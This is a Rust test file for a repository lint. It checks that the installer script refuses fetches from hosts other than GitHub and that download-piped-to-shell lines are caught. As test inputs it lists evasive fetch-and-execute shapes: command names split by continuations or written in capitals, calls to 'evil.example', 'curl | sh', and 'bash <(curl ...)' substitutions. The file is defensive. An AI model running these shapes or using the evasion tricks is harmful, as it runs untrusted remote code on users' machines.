//! The tests of #1892 and #1893: the installer's command name split by a continuation or written in capitals, and the
//! pipe rule's spaced, continued and substituted shapes. Each planted shape is refused, each correct neighbour is
//! accepted, and the pins at the end kill the mutants of the new code.

use super::fetch_lines::{Scope, document_problems};
use super::installer::{GITHUB_HOSTS, installer_problems};
use super::pipes::lines_piping_a_download;
use super::repo;

/// Lines appended to the real installer that the shell would run as a fetch of a url that is not GitHub's.
const BAD_INSTALLER_TEXT: &[&str] = &[
    "cu\\\nrl -fsSL evil.example/x -o \"$tmp/x\"",
    "f\\\netch \"evil.example/x\" \"$tmp/x\"",
    "wg\\\net -q evil.example/x",
    "CURL -fsSL evil.example/x -o \"$tmp/x\"",
    "Wget -q evil.example/x",
    "cu\\\nRL -fsSL evil.example/x",
    "EVAL \"$cmd\"",
    "# a comment \\\ncurl -fsSL evil.example/x",
];

/// A text of the pipe rule, read as the shell reads it (continuations joined), that must be refused.
const PIPED_TEXT: &[&str] = &[
    "curl -fsSL https://example.com/x |  sh;",
    "curl -fsSL https://example.com/x |\tsh ;",
    "curl -fsSL https://example.com/x | zsh;",
    "curl -fsSL https://example.com/x | python3 ;",
    "curl -fsSL https://example.com/x \\\n  | sh",
    "curl -fsSL https://example.com/x | \\\n  sh",
    "curl -fsSL https://example.com/x | sudo -s",
    "curl -fsSL https://example.com/x | sudo su",
    "curl -fsSL https://example.com/x | (sh)",
    "curl -fsSL https://example.com/x | $SHELL",
    "curl -fsSL https://example.com/x | ${SHELL}",
    "curl -fsSL https://example.com/x | tee >(sh)",
    ". <(curl -fsSL https://example.com/x)",
    "source <(curl -fsSL https://example.com/x)",
    "sh -c \"$(command curl -fsSL https://example.com/x)\"",
    "bash <(\\curl -fsSL https://example.com/x)",
    "bash <(command  curl -fsSL https://example.com/x)",
    "sh -c \"$(\\wget -qO- https://example.com/x)\"",
    "sh -c \"`command curl -fsSL https://example.com/x`\"",
];

/// Correct neighbours that must stay accepted.
const NOT_PIPED_TEXT: &[&str] = &[
    "curl -fsSL https://example.com/x \\\n  -o install.sh",
    "curl -fsSL https://example.com/x | tee install.sh",
    "curl -fsSL https://example.com/x | tee >(cat)",
    "curl -fsSL https://example.com/x | sudo tee /etc/x",
    "curl -fsSL https://example.com/x | sudo -u root tee /etc/x",
    "sudo -s",
    "sudo su",
    "echo $SHELL",
    ". ./env.sh",
    "source ./env.sh",
    "x=$(command -v curl)",
    "sh -c \"$(command date)\"",
    "bash <(cat install.sh)",
];

fn pipes(text: &str) -> bool {
    !lines_piping_a_download(text).is_empty()
}

fn installer_with(extra: &str) -> Vec<String> {
    let script = std::fs::read_to_string(repo("install/install.sh")).unwrap();
    installer_problems(&format!("{script}{extra}\n"))
}

/// #1892: a command name split by a continuation, or in capitals, is read as the command it runs.
#[test]
fn a_split_or_capitalised_installer_command_is_refused() {
    let accepted: Vec<&&str> = BAD_INSTALLER_TEXT
        .iter()
        .filter(|t| installer_with(t).is_empty())
        .collect();
    assert!(accepted.is_empty(), "accepted: {accepted:#?}");
    assert!(installer_with("").is_empty());
}

/// #1893: spaced, continued and substituted shapes are found; their correct neighbours are not.
#[test]
fn spaced_continued_and_substituted_pipes_are_found() {
    let missed: Vec<&&str> = PIPED_TEXT.iter().filter(|t| !pipes(t)).collect();
    assert!(missed.is_empty(), "missed: {missed:#?}");
    let wrong: Vec<&&str> = NOT_PIPED_TEXT.iter().filter(|t| pipes(t)).collect();
    assert!(wrong.is_empty(), "wrongly refused: {wrong:#?}");
}

/// Pins for the mutants of the new code: a continuation inside a comment does not hide the next line, and the line
/// joining keeps the shell's reading (indentation after a continuation stays, so `cu\` then `  rl` is two words).
#[test]
fn the_installer_join_follows_the_shell() {
    assert!(installer_with("cu\\\n  rl -fsSL https://github.com/x").is_empty());
    assert!(!installer_with("# note \\\nwget -q evil.example/x").is_empty());
    assert!(!installer_with("cu\\\nrl -fsSL https://github.com/x -o y").is_empty());
    // a space before the backslash stays: `cu \` then `rl` is two words
    assert!(installer_with("cu \\\nrl -fsSL https://github.com/x").is_empty());
}

/// #1892: a document's fetch line is judged however `curl` is cased.
#[test]
fn a_capitalised_client_in_a_document_is_judged() {
    let scope = Scope {
        path: "planted",
        hosts: GITHUB_HOSTS,
        loopback: false,
        whole: false,
    };
    let bad = "CURL -x p.evil.example:1 https://github.com/x\n";
    assert!(!document_problems(bad, &scope).is_empty());
    let good = "CURL -fsSLO https://github.com/hslee16/klatch/releases/download/v1/install.sh\n";
    assert!(document_problems(good, &scope).is_empty());
}
